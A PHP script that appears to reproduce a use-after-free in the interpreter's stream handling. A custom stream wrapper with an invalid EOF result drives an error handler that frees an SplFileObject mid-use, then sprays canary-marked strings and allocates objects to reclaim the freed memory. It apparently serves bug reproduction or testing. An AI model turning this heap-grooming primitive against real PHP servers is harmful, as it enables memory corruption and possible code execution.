<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : "\x41";

$spl = null;
$stream = null;
$spray = [];
$streams = [];

class InvalidEofStream {
    public $context;
    public function stream_open($path, $mode, $options, &$openedPath): bool { return true; }
    public function stream_eof() { return []; }
    public function stream_stat(): array { return []; }
    public function url_stat($path, $flags): array|false { return []; }
}

stream_wrapper_register('invalid-eof', InvalidEofStream::class);

$base = str_repeat("\x00", 199);
for ($j = 0; $j < strlen($canary); $j++) {
    $base[64 + $j] = $canary[$j];
}

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];

$context = stream_context_create([
    'stream' => [
        'error_mode' => StreamErrorMode::Silent,
        'error_handler' => static function (array $errors) use (&$spl, &$spray, $base): void {
            $spl = null;

            for ($i = 0; $i < 4000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                $spray[] = $s;
            }

            gc_collect_cycles();

            for ($i = count($spray) - 1; $i >= 0; $i--) {
                unset($spray[$i]);
            }
            $spray = [];

            for ($i = 0; $i < 500; $i++) {
                $GLOBALS['_ca'][] = new SplFileObject('php://memory', 'w+');
            }
        },
    ],
]);

$spl = new SplFileObject('invalid-eof://input', 'r', false, $context);
$resources = get_resources('stream');
$stream = end($resources);
unset($resources);
@stream_get_meta_data($stream);
exit(0);
